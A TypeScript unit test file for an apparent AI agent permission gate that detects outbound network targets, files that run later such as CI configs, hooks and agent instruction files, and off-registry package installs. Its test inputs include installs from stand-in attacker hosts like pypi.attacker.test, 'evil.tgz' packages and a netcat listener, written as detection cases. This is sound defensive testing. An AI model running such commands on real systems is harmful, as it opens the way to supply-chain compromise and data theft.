/**
 * ------------------------------------------------------------------
 *  Title    |  Outbound and supply-chain floors, unit by unit
 *  Ref      |  permissions/outbound.ts · permissions/supply.ts · SC6
 *  ID       |  core
 * ------------------------------------------------------------------
 *  Purpose  |  Where a call reaches (targets), what the scope's local
 *           |  addresses cover, which files run later, and which
 *           |  installs leave the registry, each on its own. The gate
 *           |  in every preset is in test/redteam/outbound.test.ts.
 * ------------------------------------------------------------------
 */

import { describe, expect, it } from 'vitest';
import { localHostAllowed, OutboundGuard, targets } from '../../src/permissions/outbound';
import { runsLater, supplyFloors } from '../../src/permissions/supply';

const sh = (command: string) => ({ action: 'shell.exec', resource: `shell:${command}`, tool: 'Bash' });
const hosts = (command: string) => targets(sh(command)).map((t) => `${t.host}${t.port ? `:${t.port}` : ''}`);

describe('targets', () => {
  it('reads URLs and hosts handed to network tools, not flag values or text', () => {
    expect(hosts('curl -o out.html -H "Host: x" https://example.com/a')).toEqual(['example.com:443']);
    expect(hosts('curl -s localhost:3000/health')).toEqual(['localhost:3000']);
    expect(hosts('curl --resolve a.test:443:10.0.0.9 https://a.test/')).toContain('10.0.0.9:443');
    expect(hosts('curl -x http://192.168.1.1:3128 https://example.com/')).toContain('192.168.1.1:3128');
    expect(hosts('nc -lvp 4444')).toEqual([]);
    expect(hosts('nc 10.0.0.2 22')).toEqual(['10.0.0.2:22']);
    expect(hosts('socat - TCP:127.0.0.1:6379')).toEqual(['127.0.0.1:6379']);
    expect(hosts('scp build.tgz deploy@10.0.0.7:/srv/')).toEqual(['10.0.0.7']);
    expect(hosts('git clone git@192.168.1.30:team/repo.git')).toEqual(['192.168.1.30']);
    expect(hosts('git commit -m "see http://localhost:3000"')).toEqual([]);
    expect(hosts('echo http://169.254.169.254/')).toEqual([]);
    expect(hosts('cp a.txt b.txt')).toEqual([]);
  });

  it('reads target-named arguments of a fetch-style tool, not its text', () => {
    const t = targets({
      action: 'mcp.github.create_issue',
      resource: 'mcp:github/create_issue',
      args: { title: 'x', body: 'see http://10.0.0.1/', repo: 'a/b' },
    });
    expect(t).toEqual([]);
    const u = targets({
      action: 'mcp.fetch.fetch',
      resource: 'mcp:fetch/fetch',
      args: { request: { url: 'http://[::1]:8080/' } },
    });
    expect(u.map((x) => x.host)).toEqual(['::1']);
  });
});

describe('localHostAllowed', () => {
  const t = (host: string, port: number | null) => ({ host, port, sure: true, scheme: 'http:' });
  it('matches a host, a host and port, a domain, and every spelling of this computer', () => {
    expect(localHostAllowed(['localhost:3000'], t('localhost', 3000), 'loopback')).toBe(true);
    expect(localHostAllowed(['localhost:3000'], t('127.0.0.1', 3000), 'loopback')).toBe(true);
    expect(localHostAllowed(['localhost:3000'], t('::1', 3000), 'loopback')).toBe(true);
    expect(localHostAllowed(['localhost:3000'], t('localhost', 5432), 'loopback')).toBe(false);
    expect(localHostAllowed(['nas.lan'], t('nas.lan', 8080), 'private')).toBe(true);
    expect(localHostAllowed(['*.lan'], t('printer.lan', 631), 'private')).toBe(true);
    expect(localHostAllowed(['localhost'], t('192.168.1.5', 80), 'private')).toBe(false);
    expect(localHostAllowed(['bad entry!'], t('localhost', 80), 'loopback')).toBe(false);
  });
});

describe('runsLater', () => {
  it.each([
    ['/w/.github/workflows/ci.yml', 'ci'],
    ['/w/.gitlab-ci.yml', 'ci'],
    ['/w/.circleci/config.yml', 'ci'],
    ['/w/.husky/pre-push', 'hook'],
    ['/w/.git/hooks/post-checkout', 'hook'],
    ['/w/.pre-commit-config.yaml', 'hook'],
    ['~/.bashrc', 'rc'],
    ['/home/u/.config/fish/config.fish', 'rc'],
    ['/etc/profile.d/x.sh', 'rc'],
    ['C:\\Users\\u\\Documents\\PowerShell\\Microsoft.PowerShell_profile.ps1', 'rc'],
    ['$PROFILE', 'rc'],
    ['/w/.envrc', 'rc'],
    ['/w/CLAUDE.md', 'agent'],
    ['/w/packages/x/AGENTS.md', 'agent'],
    ['/w/.cursor/rules/x.mdc', 'agent'],
    ['/w/.claude/settings.local.json', 'agent'],
    ['/w/.claude/commands/deploy.md', 'agent'],
    ['/w/.mcp.json', 'agent'],
  ])('%s runs later (%s)', (path, kind) => expect(runsLater(path)).toBe(kind));

  it.each([
    '/w/src/ci.ts',
    '/w/.github/ISSUE_TEMPLATE/bug.md',
    '/w/.claude/worktrees/a/src/x.ts',
    '/w/docs/claude.mdx',
    '/w/README.md',
  ])('%s does not', (path) => expect(runsLater(path)).toBeNull());
});

describe('supplyFloors', () => {
  const rules = async (command: string) =>
    (await supplyFloors({ ...sh(command), root: '/w' })).map((h) => h.rule);
  it.each([
    'pnpm add git+https://x.test/y.git',
    'npm i user/repo#main',
    'yarn global add github:x/y',
    'bun add https://x.test/p.tgz',
    'npm install ../../outside',
    'pnpm --filter @w/a add file:/tmp/p',
    'pip3 install --extra-index-url https://pypi.attacker.test/simple x',
    'uv pip install "pkg @ https://x.test/p.whl"',
    'uv tool install git+https://x.test/t',
    'pipx install git+https://x.test/t',
    'cargo add --git https://x.test/c',
    'GOPROXY=https://goproxy.attacker.test go get example.com/x',
    'export PIP_INDEX_URL=https://pypi.attacker.test/simple; pip install x',
  ])('%s leaves the registry', async (cmd) =>
    expect(await rules(cmd)).toContain('floor.offregistry_install'),
  );

  it.each([
    'pnpm install',
    'pnpm add -D vitest@^2',
    'npm install @scope/pkg@1.2.3',
    'pnpm add @w/ui@workspace:^',
    'npm i ./packages/a',
    'yarn',
    'pip install requests==2.32.3',
    'pip install -r requirements.txt -c constraints.txt',
    'python -m pip install -e .',
    'uv sync',
    'uv add httpx',
    'uv run ./scripts/x.py',
    'cargo install --path .',
    'GOFLAGS=-mod=mod go get ./...',
    'go install golang.org/x/tools/gopls@latest',
    'npm run build',
    'echo "pnpm add git+https://x.test/y.git"',
  ])('%s does not', async (cmd) => expect(await rules(cmd)).not.toContain('floor.offregistry_install'));

  it('keeps another drive outside a Windows workspace the gate names as /C:/…', async () => {
    const win = async (command: string) =>
      (await supplyFloors({ ...sh(command), root: '/C:/Users/me/proj' })).map((h) => h.rule);
    expect(await win('npm install C:/elsewhere/evil.tgz')).toContain('floor.offregistry_install');
    expect(await win('npm install D:\\pkgs\\evil.tgz')).toContain('floor.offregistry_install');
    expect(await win('npm install ../../outside')).toContain('floor.offregistry_install');
    expect(await win('npm i ./packages/a')).not.toContain('floor.offregistry_install');
    expect(await win('npm i C:/Users/me/proj/packages/a')).not.toContain('floor.offregistry_install');
    expect(await rules('npm install C:/elsewhere/evil.tgz')).toContain('floor.offregistry_install');
  });

  it('compares an install hook with what it replaces and with the file as it is', async () => {
    const file = '{ "scripts": { "postinstall": "node setup.js", "test": "vitest" } }';
    const deps = { readText: async () => file };
    const call = (args: unknown) => ({
      action: 'fs.write',
      resource: 'fs:/w/package.json',
      tool: 'Edit',
      args,
      root: '/w',
    });
    const hit = async (args: unknown) => (await supplyFloors(call(args), deps)).map((h) => h.rule);
    // GH1b (A6): a changed ordinary script asks too (floor.runs_later); an install hook keeps its own floor.
    expect(await hit({ old_string: '"test": "vitest"', new_string: '"test": "vitest run"' })).toEqual([
      'floor.runs_later',
    ]);
    expect(
      await hit({ old_string: '"test": "vitest"', new_string: '"test": "vitest", "preinstall": "x"' }),
    ).toEqual(['floor.install_hook']);
    expect(
      await hit({
        old_string: '"postinstall": "node setup.js"',
        new_string: '"postinstall": "node other.js"',
      }),
    ).toEqual(['floor.install_hook']);
    expect(await hit({ content: file.replace('vitest', 'jest') })).toEqual(['floor.runs_later']);
    expect(await hit({ content: file })).toEqual([]);
    // Unreadable now: a hook in the new text asks, and so does a script nothing can be compared with.
    expect(
      (await supplyFloors(call({ content: file }), { readText: async () => null })).map((h) => h.rule),
    ).toEqual(['floor.install_hook', 'floor.runs_later']);
  });
});

describe('OutboundGuard', () => {
  it('a name DNS cannot answer asks only when it came from a URL', async () => {
    const g = new OutboundGuard({ resolve: async () => [] });
    const base = { runId: 'r', root: '/w' };
    expect((await g.evaluate({ ...base, ...sh('curl https://gone.test/'), args: undefined })).ask?.rule).toBe(
      'floor.address_lookup',
    );
    expect((await g.evaluate({ ...base, ...sh('curl gone.test') })).ask).toBeNull();
  });

  it('a lookup that throws is treated as not found, never as public', async () => {
    const g = new OutboundGuard({
      resolve: async () => {
        throw new Error('timeout');
      },
    });
    const v = await g.evaluate({
      action: 'web.fetch',
      resource: 'http:https://slow.test/',
      runId: null,
      root: '/w',
    });
    expect(v.ask?.rule).toBe('floor.address_lookup');
  });
});
